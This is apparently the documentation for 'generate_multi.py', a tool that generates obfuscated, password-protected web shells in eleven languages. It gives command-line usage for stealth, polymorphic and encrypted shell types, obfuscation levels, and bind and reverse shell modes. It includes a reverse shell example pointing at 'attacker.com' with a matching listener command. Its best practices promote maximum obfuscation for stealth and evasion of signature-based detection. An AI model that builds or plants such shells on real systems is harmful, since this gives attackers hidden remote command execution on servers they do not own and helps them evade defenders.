# Shell Generator Documentation

## Overview

The `generate_multi.py` tool creates obfuscated, password-protected web shells in 11+ programming languages with multiple shell types and encryption options.

## Basic Usage

```bash
python3 generate_multi.py <password> <output_file> [options]
```

### Required Arguments

- `password` - Password to protect the shell
- `output` - Output file path (e.g., shell.php, app.py)

### Common Options

```
-l, --language LANG      Language (php, aspx, jsp, python, nodejs, ruby, bash, perl, powershell, c, go)
-t, --type TYPE          Shell type (basic, stealth, advanced, eval, oneliner, polymorphic, encrypted)
-o, --obfuscation LEVEL  Obfuscation level 0-3 (default: 2)
--encrypt                Enable encrypted communication
--cipher CIPHER          Encryption cipher (aes-gcm, aes-cbc, xor)
--mode MODE              Shell mode (web, bind, reverse)
```

## Supported Languages

| Language   | Alias       | Extension | Platform              |
|------------|-------------|-----------|----------------------|
| PHP        | php         | .php      | Apache, Nginx, IIS   |
| ASP.NET    | aspx, asp   | .aspx     | IIS                  |
| JSP        | jsp, java   | .jsp      | Tomcat, JBoss        |
| Python     | python, py  | .py       | Flask, Django        |
| Node.js    | nodejs, js  | .js       | Express              |
| Ruby       | ruby, rb    | .rb       | Rails, Sinatra       |
| Bash       | bash, sh    | .sh       | Linux/Unix           |
| Perl       | perl, pl    | .pl       | CGI                  |
| PowerShell | powershell  | .ps1      | Windows              |
| C          | c           | .c        | Compiled             |
| Go         | go, golang  | .go       | Compiled             |

## Shell Types

### Basic Shell
Simple password-protected command execution.

```bash
python3 generate_multi.py secret basic.php --type basic
```

**Use case**: Quick testing, minimal obfuscation needed

### Stealth Shell (Default)
Multiple execution methods with moderate obfuscation.

```bash
python3 generate_multi.py secret stealth.php --type stealth --obfuscation 2
```

**Use case**: General purpose, good balance of stealth and functionality

### Advanced Shell
Base64-encoded input/output for additional obfuscation.

```bash
python3 generate_multi.py secret advanced.php --type advanced
```

**Use case**: Bypassing basic input filtering

### Eval Shell
Direct code evaluation (use with caution).

```bash
python3 generate_multi.py secret eval.php --type eval
```

**Use case**: Dynamic code execution, advanced testing

### One-Liner Shell
Ultra-compact single-line shell.

```bash
python3 generate_multi.py secret oneliner.php --type oneliner
```

**Use case**: Space-constrained scenarios, quick deployment

### Polymorphic Shell
Randomly selects shell type on each generation.

```bash
python3 generate_multi.py secret poly.php --type polymorphic
```

**Use case**: Evasion, unique signatures per generation

### Encrypted Shell (Recommended)
AES-256-GCM encrypted communication.

```bash
python3 generate_multi.py secret encrypted.php --type encrypted --cipher aes-gcm
```

**Use case**: Production deployments, maximum security

## Obfuscation Levels

### Level 0: None
No obfuscation, readable code.

```bash
python3 generate_multi.py secret shell.php --obfuscation 0
```

### Level 1: Basic
Simple variable randomization.

```bash
python3 generate_multi.py secret shell.php --obfuscation 1
```

### Level 2: Medium (Default)
Variable randomization + string encoding.

```bash
python3 generate_multi.py secret shell.php --obfuscation 2
```

### Level 3: Advanced
Maximum obfuscation with dead code, multiple encoding layers.

```bash
python3 generate_multi.py secret shell.php --obfuscation 3
```

## Encryption Options

### AES-256-GCM (Recommended)
Authenticated encryption with associated data.

```bash
python3 generate_multi.py secret shell.php --type encrypted --cipher aes-gcm
```

**Features**: Integrity verification, industry standard

### AES-256-CBC
Traditional block cipher with HMAC.

```bash
python3 generate_multi.py secret shell.php --type encrypted --cipher aes-cbc
```

**Features**: Wide compatibility, proven security

### XOR
Simple XOR obfuscation (not cryptographically secure).

```bash
python3 generate_multi.py secret shell.php --type encrypted --cipher xor
```

**Features**: Fast, lightweight, basic obfuscation

## Shell Modes

### Web Shell (Default)
HTTP-based shell for web applications.

```bash
python3 generate_multi.py secret web.php --mode web
```

### Bind Shell
Target listens on a port, attacker connects.

```bash
python3 generate_multi.py secret bind.sh --mode bind --port 4444
```

Usage:
```bash
python3 shellconnect.py --bind target.com:4444 --password secret
```

### Reverse Shell
Target connects back to attacker.

```bash
python3 generate_multi.py secret reverse.sh --mode reverse \
    --target attacker.com --port 4444
```

Usage:
```bash
python3 shellconnect.py --listen 0.0.0.0:4444 --password secret
```

## Examples by Language

### PHP (Apache/Nginx)

```bash
# Encrypted PHP shell
python3 generate_multi.py p@ssw0rd shell.php --type encrypted

# Stealth with max obfuscation
python3 generate_multi.py p@ssw0rd shell.php --type stealth --obfuscation 3

# Basic shell
python3 generate_multi.py p@ssw0rd shell.php --type basic
```

### ASP.NET (IIS)

```bash
# Encrypted ASPX shell
python3 generate_multi.py p@ssw0rd shell.aspx --language aspx --type encrypted

# Advanced with obfuscation
python3 generate_multi.py p@ssw0rd shell.aspx --language aspx --type advanced
```

### Python (Flask/Django)

```bash
# Encrypted Python shell
python3 generate_multi.py p@ssw0rd app.py --language python --type encrypted

# Stealth Python shell
python3 generate_multi.py p@ssw0rd app.py --language python --type stealth
```

### Node.js (Express)

```bash
# Encrypted Node.js shell
python3 generate_multi.py p@ssw0rd server.js --language nodejs --type encrypted

# Basic Node.js shell
python3 generate_multi.py p@ssw0rd server.js --language nodejs --type basic
```

### Bash (Linux)

```bash
# Bind shell
python3 generate_multi.py p@ssw0rd bind.sh --language bash --mode bind

# Reverse shell
python3 generate_multi.py p@ssw0rd reverse.sh --language bash --mode reverse \
    --target 192.168.1.100 --port 4444
```

## Custom Parameter Names

Override default parameter names:

```bash
python3 generate_multi.py secret shell.php \
    --param-pass myauth \
    --param-cmd mycmd
```

Connect with custom parameters:
```bash
python3 remoteshell.py http://target/shell.php --param mycmd --password secret
```

## Output Information

After generation, you'll see:

```
[+] Generated <type> <language> shell
[+] Password: '<password>'
[+] Output: <file> (<size> bytes)
[+] Obfuscation level: <level>
[+] Password parameter: <param>
[+] Command parameter: <param>

[+] Usage:
    <connection command>
```

## Best Practices

1. **Use encryption** for all production shells (`--type encrypted`)
2. **Use strong passwords** (16+ characters, mixed case, numbers, symbols)
3. **Max obfuscation** for stealth (`--obfuscation 3`)
4. **Test locally** before deployment
5. **Clean up** shells after use
6. **Document** deployed shells for cleanup

## Security Considerations

- **Password Storage**: Hashes stored in shell (MD5/SHA1/SHA256)
- **Encryption**: AES-256-GCM recommended for authenticated encryption
- **Obfuscation**: Not a substitute for encryption
- **Detection**: Higher obfuscation reduces signature-based detection

## Troubleshooting

### "Could not import generators module"

Ensure you're in the project root directory and `generators/` exists.

### Shell doesn't execute

- Check password is correct
- Verify correct parameter names
- Check web server logs for errors
- Test with `--obfuscation 0` for debugging

### Encrypted shell connection fails

- Ensure `cryptography` module is installed
- Verify matching cipher on client (`--cipher aes-gcm`)
- Check password matches exactly

## Advanced Usage

### Batch Generation

```bash
# Generate shells for all languages
for lang in php aspx jsp python nodejs ruby; do
    python3 generate_multi.py secret shell_$lang.${lang%.*} \
        --language $lang --type encrypted
done
```

### Testing Different Obfuscation Levels

```bash
# Generate comparison set
for i in 0 1 2 3; do
    python3 generate_multi.py secret shell_obf$i.php --obfuscation $i
done
```

## See Also

- [REMOTESHELL.md](REMOTESHELL.md) - Client usage
- [MODULES.md](MODULES.md) - Operation modules
- [SETUP.md](SETUP.md) - Installation guide
